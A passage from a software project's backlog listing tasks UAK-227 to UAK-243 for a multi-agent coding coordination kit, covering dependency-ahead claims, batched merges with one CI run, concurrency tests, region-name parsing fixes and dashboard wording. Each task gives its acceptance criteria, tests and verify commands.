- **Tests:** a_handed_in_task_frees_what_it_did_not_touch, a_region_it_did_not_change_is_free, a_reject_takes_back_what_is_free, a_part_lost_after_a_reject_is_named, the_refusal_says_what_would_not_wait, two_narrowed_tasks_on_one_line_are_refused_at_the_merge
- **Verify:** `python3 kit/.uak/tests/test_claim_narrow.py && python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** `done_mutate` in kit/.uak/bin/lib/done.sh (the move to REVIEW); `check_collisions` in kit/.uak/bin/lib/claim.sh reads the paths of every live claim; `by_region` in kit/.uak/bin/lib/regions.py maps changed lines to regions

## UAK-227 · A task starts on the work it depends on while that work waits for its review

- **Type:** feature
- **Priority:** P1
- **Estimate:** 14 h
- **Depends on:** UAK-226
- **Paths:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/wt, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_claim_ahead.py, kit/.uak/tests/timings/test_claim_ahead.txt, kit/.uak/docs/CLI.md#row:claim, kit/.uak/docs/PROTOCOL.md#new:block:ahead
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/messages.sh
- **Acceptance:** a task whose dependency is handed in (REVIEW) and not yet integrated can be claimed: `wt new ID` makes its branch from the dependency's handed-in commit and records on the claim which task and which commit it stands on. A dependency that is only claimed, blocked or available is still refused as today: the work must be finished, only its review and merge pending. Why: on 2026-11-30 two tasks waited for UAK-217 for hours after its code was written. A processor does not wait for a branch to be decided: it goes on along the way it expects, keeps what it did apart, and throws it away only when the guess was wrong; a handed-in task is approved far more often than not, and the guess costs nothing when it is right, what stands on unmerged work is kept apart until it is safe: `done` of the task is refused while its dependency is not INTEGRATED, with the one command that waits for it; when the dependency is integrated the task takes the base in (a merge, no rewrite of history) and its PR shows only its own changes, a wrong guess is handled, not hidden: when the dependency gets a new commit after a reject, the owner of the task that stands on it gets one message with the commit to take in, and `uak next` says it until it is done; when the dependency is cancelled or released, the task is moved to BLOCKED with the reason and nothing of it can be handed in. Each of these is recorded, so that how often starting ahead paid and how often it was redone can be counted, it does not chain blindly: a task can stand on a task that itself stands on unmerged work only when the project says so (`Ahead-Depth: N` in `PROJECT.md`, 1 when absent); the merge gate integrates nothing whose dependency is not integrated, whatever the order of approval, the reviewer of the task sees what it stands on: the hand-in and `uak review --start` say which commits are the dependency's and not under review, it is one task with five files of the engine because the three steps must change together: a claim ahead without the check at the hand-in would let unmerged work be handed in, and the check without the message of a wrong guess would leave a task standing on a commit that is gone
- **Tests:** a_task_starts_on_a_dependency_in_review, a_dependency_only_claimed_is_still_refused, done_waits_for_the_dependency, a_new_commit_of_the_dependency_reaches_the_owner, a_cancelled_dependency_blocks_the_task, the_depth_is_bounded
- **Verify:** `python3 kit/.uak/tests/test_claim_ahead.py`
- **Next step:** `check_dependencies` in kit/.uak/bin/lib/claim.sh (the refusal `dependency-in-review`); where kit/.uak/bin/wt makes the branch from the base; `done_mutate` in kit/.uak/bin/lib/done.sh

## UAK-228 · Approved tasks are merged together: one run of CI for all, and the base is the commit that was tested

- **Type:** feature
- **Priority:** P1
- **Estimate:** 20 h
- **Depends on:** UAK-223, UAK-227
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/github.sh, kit/.uak/tests/test_merge_train.py, kit/.uak/tests/timings/test_merge_train.txt, kit/.uak/docs/CLI.md#row:merge, kit/.uak/docs/PROTOCOL.md#new:block:train
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/regions.py
- **Acceptance:** `uak merge` takes every task that is approved and waiting, in the order of the queue and after its dependencies, and builds one candidate: the base with each of them merged in turn, each checked on the tree as it is at its turn exactly as a single merge is checked today (approved commit, scope, regions, rows and entries joined and proved, secrets, generated files). The candidate is pushed to a branch of its own, CI runs once on it, and when every run is green the base is moved to that same commit and every task of it is recorded INTEGRATED in one push of base and claims. Why: on 2026-11-30 the tasks were merged one at a time, each waiting for the base's CI after the one before (about half an hour each), so four approved tasks took two hours to land; and the base was red six times on commits that only changed documents, because what was pushed was never the commit that had been tested. A processor finishes many instructions out of order and still makes them final in order, several at a time, and only what is proved; what fails is dropped without a trace, the base is never a commit that was not tested: with `Merge-Engine: ci` nothing reaches the base except by moving it to a candidate whose runs are all green; the protected check of the forge is met by the candidate's own runs, so no rule is bypassed, a failure costs one task, not all: when the candidate is red, the gate finds which task breaks it by halves (the first half alone, then the rest), lands every task that is green without it, and sends the one that fails back to its owner with the job and the lines that failed. A job that fails and passes when it alone is run again, with no change, is recorded on the claims branch as unstable with its name (once per candidate, never a second time), so that it can be counted; it does not send a task back, what today goes to a person still does: a task the gate cannot merge alone (a file of the engine, a file outside its `Paths`, a proof that fails) leaves the candidate and goes to the human queue with its reason, and the rest go on; a task approved while a candidate is being tested waits for the next one, it survives being stopped: a merge killed at any point (the machine, the network) leaves the base and the claims as they were or fully moved, never between; the next `uak merge` finds the candidate, reads its runs and goes on or starts again, and says which. A test kills it at each step, with one task approved it does what a single merge does today, in the same time or less
- **Tests:** approved_tasks_land_in_one_candidate, the_base_is_the_commit_that_was_tested, a_red_candidate_sends_back_only_its_culprit, an_unstable_job_is_recorded_and_not_blamed, a_task_for_the_human_leaves_the_candidate, a_killed_merge_leaves_nothing_between, one_task_is_merged_as_today
- **Verify:** `python3 kit/.uak/tests/test_merge_train.py && python3 kit/.uak/tests/test_row_merge.py`
- **Next step:** the queue and its lock in kit/.uak/bin/lib/review-merge.sh (`enqueue`, `lock`, `finalize`); how it waits for the base's runs today; kit/.uak/bin/lib/github.sh reads the runs of a commit

## UAK-229 · Many agents at once, every order, a merge killed half way: the result is what one agent after another would have made

- **Type:** test
- **Priority:** P0
- **Estimate:** 10 h
- **Depends on:** None
- **Test-First:** no (the task is the test; it passes on what works today and reports what does not)
- **Paths:** kit/.uak/tests/test_parallel_serial.py, kit/.uak/tests/timings/test_parallel_serial.txt
- **Reads:** kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/done.sh
- **Acceptance:** one test drives the whole way with real processes on a repository of its own: twelve tasks whose `Paths` meet in every way the kit allows (whole files, functions of one file, rows of one table, new blocks, a file and a directory above it), claimed, built, handed in, reviewed and merged by several identities at the same time, in an order drawn from a seed it prints. Why: every part of the parallel work has its own test and none proves the promise itself; a database calls it serializable: whatever the order, the result must be one that the tasks, done one after another, could have made, what must hold after every run, for at least twenty seeds: every task is INTEGRATED exactly once or refused with a reason the kit names; the base holds every change of every integrated task and no line that no task wrote; no line was changed outside the reserve of the task that changed it; the final files are the same as merging the same tasks one by one in the order they were integrated; the claims branch and the base agree (no task INTEGRATED whose change is not in the base, none in the base and not INTEGRATED), it is also stopped on purpose: a claim, a hand-in and a merge are killed at a point drawn from the seed, and after the next command the same things hold; two merges started at the same instant never both write the base, when something does not hold, the test fails with the seed and the smallest order that shows it, and the task ends there: the defect is written up for a task of its own, and the case is left failing under a name that says so only when the human says to keep it; nothing of the engine is changed here, it runs within the time its shard has; where the whole set is too slow for every push, a short set of seeds runs always and the long one says how to run it
- **Tests:** any_order_gives_what_one_after_another_gives, no_line_outside_a_reserve_is_changed, the_board_and_the_base_agree, a_killed_step_leaves_nothing_between, two_merges_at_once_write_the_base_once
- **Verify:** `python3 kit/.uak/tests/test_parallel_serial.py`
- **Next step:** how kit/.uak/tests/test_row_merge.py and test_region_claims.py build a repository with a claims branch and run two tasks to the merge; the kit's helpers for a temporary remote
## UAK-230 · The layout test of the agent's changes stops failing by chance

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_dashboard_agent_ui.py, pages/dash/js-23-agent-changes.js, kit/.uak/tests/timings/test_dashboard_agent_ui.txt
- **Reads:** kit/.uak/tests/test_dashboard_layout.py, pages/dash/js-01-prelude.js
- **Test-First:** no (the case exists and passes most of the time; the task finds why it fails and proves the cause with a run that fails every time before the fix)
- **Acceptance:** `the_humans_own_layout_survives_an_agents_change` failed at least six times on 2026-12-01, twice on main (runs 46699812648 and 46781634026), always at "and it is what the page shows after the reload, over the agent's", with the layout still in the default order. Each failure kept main red until someone ran it again, about twenty minutes each time. The cause is found and written in the test's comment with the evidence: either the page reads the person's arrangement after it draws (a defect of the page: fixed in `js-23-agent-changes.js`, and a person could see it too), or the test reads the page before it finished (a defect of the test: it waits for the thing it checks, never for a number of milliseconds), a new case runs the same scene twenty times with the processor loaded and fails if one run differs; before the fix it fails on this machine or on CI, and the task says where and in how many of the twenty, no existing assertion is weakened: a line of the old case changes only when it is the wait itself, and the human allows it by name
- **Tests:** the_layout_survives_twenty_runs_under_load
- **Verify:** `python3 kit/.uak/tests/test_dashboard_agent_ui.py`
- **Next step:** the last lines of `the_humans_own_layout_survives_an_agents_change` in kit/.uak/tests/test_dashboard_agent_ui.py (the reload and `layout_in`); how the page restores the arrangement in pages/dash/js-23-agent-changes.js; `twenty_runs_under_load` in kit/.uak/tests/test_flaky_guard_race.py is the shape of a test under load

## UAK-231 · The join of entries refuses a list whose kind changed on the base

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-223
- **Paths:** kit/.uak/bin/lib/regions.py#item_join,#item_proof,#kind_changed,#moved_held, kit/.uak/tests/test_item_merge.py, kit/.uak/tests/timings/test_item_merge.txt
- **Acceptance:** the proof compares the kind of the list between the base and the result, and between the merge base and the task's tip, never between the merge base and the base. When someone changes the kind of the same statement on the base while a task adds an entry, the join keeps the base's frame and writes the task's entry in the other dialect, and the proof accepts it: merge base `L=(x)`, base `declare -A L=([x]=1)`, tip `L=(x a)`, spec `L:new:item:a` gives `declare -A L=([x]=1 a)`, which bash refuses (the reviewer of UAK-223, 2026-12-01). The same the other way gives `L=(x [a]=2)`. Both the builder and the proof refuse when the kind differs between the merge base and the base, with a sentence that names both kinds, and the merge goes to the human with the base unchanged, the same question is asked for every pair of kinds the reader knows in each language (Python list, tuple, set, dict; JavaScript array, object; shell array, associative array): each pair is either refused or shown by the test to give a file that still means what both wrote, the sentence of a moved entry names the entry that moved: with every entry held, merge base `a b c` and tip `c a b`, it says `a` moved although `c` did. The refusal stays; the name is the right one
- **Tests:** a_kind_changed_on_the_base_goes_to_the_human, the_moved_entry_is_the_one_named
- **Verify:** `python3 kit/.uak/tests/test_item_merge.py`
- **Next step:** `kind_changed`, `item_join` and `item_proof` in kit/.uak/bin/lib/regions.py (where the kinds of the merge base, the base and the tip are read); `moved_held` for the name

## UAK-232 · An agent with no harness or model on record is told at once

- **Type:** feature
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak-coordination#coord_who,#coord_event, kit/.uak/bin/lib/hints.sh, kit/.uak/tests/test_who_unknown.py, kit/.uak/tests/timings/test_who_unknown.txt, kit/.uak/docs/PROTOCOL.md#new:block:who
- **Reads:** kit/.uak/bin/hook, kit/.uak/bin/lib/status.sh
- **Acceptance:** on 2026-12-01 every agent of the day was on the dashboard as "not recorded": they were started by another agent with only `UAK_AGENT`, in worktrees where no session hook had run, and the kit wrote `unknown/unknown` on every event without a word. The human asked why; nobody had been told. A command that writes an event (claim, heartbeat, done, review, merge) and finds no harness or no model prints one line once per task and identity: what is missing, and the two ways to give it (`UAK_HARNESS=… UAK_MODEL=…` on the command, or the session hook of the harness). It refuses nothing. Why: the policy of which model does which work cannot be measured when the record is empty, and a tool that says nothing is not used (the human, 2026-11-30), the line is not printed when both are known, nor to a person at a terminal who is not an agent, nor twice for the same task and identity, `kit/.uak/docs/PROTOCOL.md` says, in the block for an agent that starts other agents, that each one carries its own harness and model on every command
- **Tests:** an_unknown_agent_is_told_once, a_known_agent_hears_nothing, the_line_names_both_ways
- **Verify:** `python3 kit/.uak/tests/test_who_unknown.py`
- **Next step:** `coord_who` in kit/.uak/bin/uak-coordination (it falls back to `unknown`); where the hints of a command are printed in kit/.uak/bin/lib/hints.sh

## UAK-233 · A free agent is offered the task it can start on work that is in review

- **Type:** feature
- **Priority:** P1
- **Estimate:** 8 h
- **Depends on:** UAK-227
- **Paths:** kit/.uak/bin/lib/status.sh#next_ahead,#status_ahead, kit/.uak/bin/uak-coordination#coord_next, kit/.uak/bin/lib/done.sh#integrate_mutate,#ahead_commits_note,#done_ahead_gate, kit/.uak/bin/lib/claim.sh#claim_ahead_check, kit/.uak/docs/CLI.md#row:dependency-pending, kit/.uak/docs/WHY.md, kit/.uak/tests/test_claim_ahead_next.py, kit/.uak/tests/timings/test_claim_ahead_next.txt
- **Reads:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/wt
- **Acceptance:** `uak next` for a free agent still says "waits on X (REVIEW)" for a task that could start now on X; only `uak status --task` says it can. The agent that does not ask never learns it, and the 89 hours UAK-227 was built for are still waited. `uak next` offers it, after the tasks that wait for nothing, with the command that starts it (`bash .uak/bin/wt new ID`) and the cost in one line: it is redone if X changes. With `Ahead-Depth: 0` nothing is offered, `uak integrate ID` records a task as INTEGRATED while a task it depends on is still in REVIEW, without a word about it (the code reached the base by hand, outside the gate). It still records it, since the code is in the base, and the record and the output name each dependency that is not INTEGRATED, sentences that say more than was checked are made true: a value of `Ahead-Depth` too large for the shell is refused as too large, not as "is 0"; after the dependency's history was rewritten, its old commits are called rejected, not "reviewed as X"; `Ahead-Result` does not say "0 redos" when a new hand-in of the dependency was never taken in, and `uak done` asks for it first; `uak status` prints the task's real tip in the command it suggests, not the word `TIP`, the two new refusals of UAK-227 have their own row of result codes, and the incident (89 hours waited for a dependency that was only in review, read from the metrics of 2026-12-01) is in `kit/.uak/docs/WHY.md`
- **Tests:** next_offers_a_task_ahead, depth_zero_offers_nothing, integrate_names_an_open_dependency, a_huge_depth_is_refused_as_too_large, a_rewritten_dependency_is_called_rejected, done_asks_for_the_pending_take_in
- **Verify:** `python3 kit/.uak/tests/test_claim_ahead_next.py && python3 kit/.uak/tests/test_claim_ahead.py`
- **Next step:** `next_ahead` in kit/.uak/bin/lib/status.sh and `coord_next` in kit/.uak/bin/uak-coordination (what a free agent is told); `integrate_mutate` and `ahead_commits_note` in kit/.uak/bin/lib/done.sh; `claim_ahead_check` in kit/.uak/bin/lib/claim.sh (the depth)

## UAK-234 · A region whose name has an accent is read as a region

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-223
- **Paths:** kit/.uak/bin/lib/backlog.sh#normalize_paths, kit/.uak/bin/lib/plan.sh#plan_regions_check, kit/.uak/tests/test_region_names.py, kit/.uak/tests/timings/test_region_names.txt
- **Reads:** kit/.uak/bin/lib/regions.py
- **Acceptance:** `u.py#ñandú` is read by `normalize_paths` as a file named `u.py#ñandú`, in silence: the task then holds a file that does not exist and the function is free for another claim. A name with a capital accent (`#Ámbito`) is folded to lower case, so it never matches the region of the file, and a file whose name has a capital accent, written exactly, is reported as "does not exist yet" (found while building UAK-224 and UAK-222, 2026-12-01). A region name is whatever the language of the file allows as a name (Python and JavaScript allow letters beyond ASCII), compared byte for byte, never folded; a name the kit cannot hold is refused with the name and the reason, never read as part of a file name, the fold of capitals stays where it was meant: the comparison of paths on file systems that ignore case, and only there. The test shows a path that differs only by case still meets, and a region that differs only by case does not, every reader gives the same answer for these names: the plan, the claim, `uak plan --check`, the hand-in and the gate, shown by one table of names run through each
- **Tests:** an_accented_region_is_a_region, a_capital_accent_is_not_folded, a_name_that_cannot_be_held_is_refused, every_reader_agrees_on_the_names
- **Verify:** `python3 kit/.uak/tests/test_region_names.py && python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** `normalize_paths` in kit/.uak/bin/lib/backlog.sh (the pattern of a region name and the `sed` that folds capitals); `plan_regions_check` in kit/.uak/bin/lib/plan.sh

## UAK-235 · A task with no pull request is not counted as one

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/dash.py#checks_refresh,#un_empty,#task_prs, kit/.uak/tests/test_dashboard_checks_pr.py, kit/.uak/tests/timings/test_dashboard_checks_pr.txt
- **Acceptance:** `checks_refresh` takes any text in a task's `PR` field as a pull request: `-`, `none` and a branch name make the Checks component say "no forge" for a project whose tasks have no pull request at all, and the empty state of the card gives the wrong command (seen while reviewing UAK-216, 2026-12-01). A pull request is a URL of a forge or a number; anything else is none, in `checks_refresh` and in `un_empty`, through one function, the test gives each value (`-`, `none`, a branch, empty, a number, a URL of each forge the kit knows) and the state the card shows for it
- **Tests:** a_dash_is_not_a_pull_request, each_value_gives_its_state
- **Verify:** `python3 kit/.uak/tests/test_dashboard_checks_pr.py`
- **Next step:** `checks_refresh` and `task_prs` in kit/.uak/bin/lib/dash.py (the `any_pr` line); `un_empty` for the card's empty state

## UAK-236 · Every reader of a live reserve has a test that can fail

- **Type:** bug
- **Priority:** P1
- **Estimate:** 6 h
- **Depends on:** UAK-223
- **Paths:** kit/.uak/bin/lib/done.sh#claim_way_out,#done_region_check, kit/.uak/bin/lib/plan.sh#plan_amend_mutate,#plan_waits_notice, kit/.uak/tests/test_claim_narrow_readers.py, kit/.uak/tests/timings/test_claim_narrow_readers.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/backlog.sh
- **Acceptance:** UAK-226 made every reader of what a live task holds use one helper. Three of them can be put back to the whole `Paths` and no test fails: the two of the merge gate (`rm_region_check`, `rm_genlib_claims`) and the one of the hand-in (`done_region_check`); the reviewer found no case where the result differs, only the holder named in the message. For each of the three the test builds a case where the answer differs (a task handed in and narrowed, another task that changes what it freed) and fails when the reader is put back; where no such case can exist, the test says why and the reader's comment says it too, two readers in `plan.sh` still read the whole `Paths` of a live task (an amend that compares with the other claims, and what `uak plan --check` says will wait): both use the helper, so a plan is not told to wait for what a handed-in task already freed, `claim_way_out` has its own copy of the rule of what meets, and it does not know entries of a list (UAK-223): after a refusal it can offer `PATH#NAME` as "would not wait" while the holder holds an entry of NAME. It asks the same function the claim asks, an amend that removes a path from a task after it was narrowed leaves `Holds` without it
- **Tests:** each_gate_reader_can_fail, the_hand_in_reader_can_fail, a_plan_does_not_wait_for_what_was_freed, the_way_out_knows_entries, an_amend_after_narrowing_updates_what_is_held
- **Verify:** `python3 kit/.uak/tests/test_claim_narrow_readers.py && python3 kit/.uak/tests/test_claim_narrow.py`
- **Next step:** `held_norm` and `claim_way_out` in kit/.uak/bin/lib/done.sh; the lines of `plan_amend_mutate` and `plan_waits_notice` in kit/.uak/bin/lib/plan.sh that read `field "$c" Paths`

## UAK-237 · The second page of the wizard says what happened to the change

- **Type:** bug
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/setup.py#SetupServer.ask_discard,#SetupServer.ask_apply, pages/setup/js-10-dash-ask.js, kit/.uak/bin/lib/workspace.js, kit/.uak/tests/test_dashboard_ask_pages.py, kit/.uak/tests/timings/test_dashboard_ask_pages.txt
- **Reads:** kit/.uak/tests/test_dashboard_ask.py, kit/.uak/docs/SECURITY.md
- **Acceptance:** a page that presses Discard while another page's Apply is running gets `discarded: false` and shows the empty field, as if nothing had been applied; the change was applied. It says so, in the person's language: the change was applied from another page, and the command that takes it back (the reviewer of UAK-218, 2026-12-01), a person who presses Cancel before the server answered the request has no id to send, is refused as stale and reads "decided or replaced in another page", which is not what happened. The page waits for the id, or says the request is still starting; a preview that arrives afterwards can be discarded, eight requests that apply the same preview at the same instant apply it once (seven are refused), and an apply racing a discard ends applied once or not at all: the reviewer ran both by hand; they are in the suite, with real threads against the real server, nothing of the rule changes: the person applies exactly what they were shown, and every new sentence has its Spanish
- **Tests:** a_discard_that_lost_says_it_was_applied, a_cancel_before_the_answer_is_not_called_stale, eight_applies_at_once_apply_once, an_apply_racing_a_discard_ends_whole
- **Verify:** `python3 kit/.uak/tests/test_dashboard_ask_pages.py && python3 kit/.uak/tests/test_dashboard_ask.py`
- **Next step:** `ask_discard` and `ask_apply` in kit/.uak/bin/lib/setup.py (what `discarded: false` means); `askCancel` and the stale notice in pages/setup/js-10-dash-ask.js
## UAK-238 · Every blank is tried at each place of a pull request field

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-235
- **Paths:** kit/.uak/tests/test_dashboard_checks_pr.py, kit/.uak/tests/timings/test_dashboard_checks_pr.txt
- **Reads:** kit/.uak/bin/lib/dash.py, pages/dash/js-21-live.js
- **Test-First:** no (the case passes on the code as it is; it is shown to fail by breaking the code in a copy)
- **Acceptance:** the blanks of a `PR` field are written out three times in the page (`ckIsPr`, and the start and the end of the trim in `ckElse`) and once in `task_prs`. The table of the test holds a handful of rows written by hand; with U+00A0 taken out of the page's trim at the END of the field, every test still passes (the reviewer of UAK-235, 2026-12-02, round 5). A new case generates the rows instead: each of the 29 characters Python's `strip()` removes, and U+FEFF and U+200B which are not blanks, at the start, at the end, at both ends and right after `://` of a readable pull request address, and around a number; for each row the answer of `task_prs` is the one the rule gives (a padded readable address or number is still read; a blank right after `://` leaves no address; U+FEFF and U+200B are text), and the page's own code, run under node as the file already does, gives the same answer, the case fails when any one of the four places loses any one blank: shown, in a copy of the kit, for U+00A0 and U+2028 taken out of each place in turn (eight broken copies, eight reds), and the hand-in lists them, where node is missing the case prints `SKIP … (no node)` for the half that needs the page and the result line counts it, as the file's other case does; the Python half always runs, no existing line of the test changes
- **Tests:** every_blank_is_tried_at_each_place
- **Verify:** `python3 kit/.uak/tests/test_dashboard_checks_pr.py`
- **Next step:** `TABLE` and `the_page_agrees_on_every_row` in kit/.uak/tests/test_dashboard_checks_pr.py (how the page's code is taken from the generated dash.html and run under node); `ws` in `task_prs` of kit/.uak/bin/lib/dash.py
## UAK-239 · The forge-fault table does not depend on a one-second bound

- **Type:** test
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-228
- **Paths:** kit/.uak/tests/test_merge_train.py#a_forge_answer_cut_short_is_unread, kit/.uak/tests/test_merge_train.py#CI_HARNESS, kit/.uak/tests/timings/test_merge_train.txt
- **Reads:** kit/.uak/bin/lib/github.sh, kit/.uak/bin/lib/review-merge.sh
- **Test-First:** no (the case is red only under load; the hand-in shows it red before and green after under the same load)
- **Acceptance:** `a_forge_answer_cut_short_is_unread` runs its whole table with `UAK_FORGE_READ_SECONDS=1`. Only the mode `hang` needs a short bound; in every other cell a read that comes BEFORE the faulted one (or the faulted one itself) is stopped at one second when the machine is busy, the fake `gh` never writes `faulted`, and the cell fails with `the read was reached`. After the change, a short bound is used only where the cell is about the bound (`hang`), and every other cell runs with a bound a loaded machine does not reach; a `hang` cell whose earlier reads may be slow must not fail for that either (its sleep and its bound are set so that only the faulted read can run out), shown under load, on the code before and after: with six busy loops running beside it (one per core), the case alone (`--case a_forge_answer_cut_short_is_unread`) three times in a row: red at least once before the change, green three times after. The hand-in gives the commands and the six result lines, the table keeps every cell (130) and every assertion; no cell is dropped or made weaker, and the full merges at the end are unchanged unless they carry the same one-second bound (then the same rule), any other place of the file where a bound of one or two seconds can fail a case that is not about the bound is listed in the hand-in (found by reading, not fixed here unless it is in the Paths), the case is not slower than today by more than 20 s on an idle machine
- **Tests:** a_forge_answer_cut_short_is_unread
- **Verify:** `python3 kit/.uak/tests/test_merge_train.py --case a_forge_answer_cut_short_is_unread`
- **Next step:** the `r.run(… env={"UAK_FORGE_READ_SECONDS": "1", "FAULT_SLEEP": "5"} …)` line of the case and the loop over the cells in `CI_HARNESS`; `gh_read` in kit/.uak/bin/lib/github.sh (how the bound stops a call)
## UAK-240 · An amend does not give back a region another task took

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-236
- **Paths:** kit/.uak/bin/lib/plan.sh#plan_amend_mutate, kit/.uak/tests/test_amend_after_narrow.py, kit/.uak/tests/timings/test_amend_after_narrow.txt
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/tests/test_claim_narrow_readers.py
- **Test-First:** yes
- **Acceptance:** reproduced by the reviewer of UAK-236 (2026-12-03): HACK-001 holds `alpha`, `beta` and a file, changes only `alpha` and hands in, so its reserve narrows; HACK-002 claims `beta`; HACK-001 is rejected; an amend of HACK-001 that keeps its Paths (only Verify changes) checks nothing, because it compares the new Paths with the OLD Paths and finds nothing added, and moves the task to CLAIMED, where its whole Paths count again: both tasks hold `beta` and no command says so. After the change an amend checks, against every other live task, each entry of the new Paths that the task did not hold at the moment of the amend (what `held_paths` gives for its own claim), not only what the Paths gained, such an amend is refused before anything is written, naming the entry, the task that holds it and its owner, and the two ways out (drop the entry from the Paths, or wait for that task); the task stays in REVIEW with its reject, its record unchanged, an amend that drops the lost entry passes, and after it `uak status --task` of both tasks shows no entry held twice, a task that was never narrowed, and a narrowed task that lost nothing, amend exactly as today (the cases of test_plan_amend_overlap.py and test_claim_narrow_readers.py still pass unchanged), two tasks amended in one file are still judged with their NEW Paths, whatever their order, the rewrite of `Holds` at an amend keeps, of an old entry and a new one that overlap, the one inside the other: no test fails today when the new one is always kept (the same review). A case covers it: old `f.py#a` with new `f.py`, and old `LIMITS:item:a` with new `LIMITS`
- **Tests:** an_amend_does_not_take_back_what_another_task_took, an_amend_that_drops_the_lost_entry_passes, a_task_that_lost_nothing_amends_as_before, the_entry_inside_the_other_is_kept
- **Verify:** `python3 kit/.uak/tests/test_amend_after_narrow.py && python3 kit/.uak/tests/test_plan_amend_overlap.py`
- **Next step:** the subshell of `plan_amend_mutate` in kit/.uak/bin/lib/plan.sh that builds `paths-added`; `held_paths_var` and `held_lost` in kit/.uak/bin/lib/done.sh (what a narrowed, rejected task holds)

## UAK-241 · A region name holds no character that cannot be seen

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-234
- **Paths:** kit/.uak/bin/lib/backlog.sh#normalize_paths, kit/.uak/bin/lib/metrics.py#reserve, kit/.uak/tests/test_region_name_bytes.py, kit/.uak/tests/timings/test_region_name_bytes.txt
- **Reads:** kit/.uak/bin/lib/regions.py, kit/.uak/tests/test_region_names.py, kit/.uak/tests/test_plan_check.py
- **Test-First:** yes
- **Acceptance:** since UAK-234 every byte beyond ASCII counts as a letter of a region name, so `x.py#new:a<U+200B>b` and `x.py#new:ab` are two reserves that look the same on the screen (the reviewer of UAK-234, 2026-12-03). A name that holds U+200B, U+200C, U+200D, U+2060, U+FEFF, U+00A0, any other blank Python's `isspace()` knows, a control character, or bytes that are not UTF-8, is refused with the entry, the code point (or the byte) and where it is in the name, a name that is only combining marks, or starts with one, is refused the same way, composed and decomposed forms (`ñ` as one code point, `n` + U+0303) are two names because the file's bytes decide; they are still accepted, and when a plan holds both forms of one name in one file, `plan --check` says so in one line (a note, not a refusal), the answers are the same in the caller's locale and under `LC_ALL=C`, on Linux, macOS and Windows (the test runs both), `reserve()` in metrics.py reads Paths with its own copy of the rule: it refuses and accepts the same entries as `normalize_paths` for the table of this test and of test_region_names.py (one table, both readers), the partial case of `plan --check` lost its only example with UAK-234 (an entry whose one part cannot be written is offered without that part and the JSON lists it under `refused`): a case of this file builds it with a name the kit still refuses, every Paths value of docs/plans and of the live tasks of this repository reads as before (the hand-in says how many were compared)
- **Tests:** an_invisible_character_is_refused, a_name_of_combining_marks_is_refused, both_forms_of_a_name_are_said, metrics_reads_names_as_the_claim_does, a_part_left_out_is_listed
- **Verify:** `python3 kit/.uak/tests/test_region_name_bytes.py && python3 kit/.uak/tests/test_region_names.py`
- **Next step:** the awk of `normalize_paths` in kit/.uak/bin/lib/backlog.sh that classifies the bytes of a name; `reserve` in kit/.uak/bin/lib/metrics.py

## UAK-242 · The sentences of the dashboard card are true in the same tab

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-237
- **Paths:** kit/.uak/bin/lib/setup.py#SetupServer.ask_discard,#SetupServer.ask_apply, pages/setup/js-10-dash-ask.js, kit/.uak/bin/lib/workspace.js, kit/.uak/tests/test_dashboard_ask_pages.py, kit/.uak/tests/timings/test_dashboard_ask_pages.txt
- **Reads:** kit/.uak/bin/lib/dash.py, kit/.uak/tests/test_dashboard_ask.py
- **Test-First:** yes
- **Acceptance:** a Discard pressed in the SAME page while its own Apply runs is told the change is being applied "from another page" (the reviewer of UAK-237, 2026-12-03, from the code). While the page's own Apply is in flight its Discard cannot be pressed, and the server's sentence no longer says where the Apply came from when it cannot know: it says the change is being applied (or was applied), which is true in both cases, "`--undo` takes back each change that was applied" is said in three sentences about the undo of the dashboard's layout (read in kit/.uak/bin/dash and `ui_undo`), and that command takes back the last action each time it runs: the sentences say what one run does and that it is run again for the one before, the reset `if phase != "applying"` in `ask_discard` cannot be reached since UAK-237, and `dash.ui_undo_all = None` in the racing test does nothing: both go, English and Spanish say the same; the screens of the changed states are captured by the test under `UAK_SHOTS`
- **Tests:** a_discard_cannot_be_pressed_during_its_own_apply, the_undo_sentence_says_what_one_run_does
- **Verify:** `python3 kit/.uak/tests/test_dashboard_ask_pages.py && python3 kit/.uak/tests/test_dashboard_ask.py`
- **Next step:** `askLeave` and the Apply handler in pages/setup/js-10-dash-ask.js; `ask_discard` in kit/.uak/bin/lib/setup.py; `ui_undo` in kit/.uak/bin/lib/dash.py (what one run takes back)

## UAK-243 · The offer of a task ahead can be read by a program, and its row cites a measure that exists

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-233
- **Paths:** kit/.uak/bin/uak-coordination#coord_next, kit/.uak/bin/lib/done.sh#integrate_mutate, kit/.uak/docs/WHY.md, kit/.uak/tests/test_claim_ahead_next.py, kit/.uak/tests/timings/test_claim_ahead_next.txt
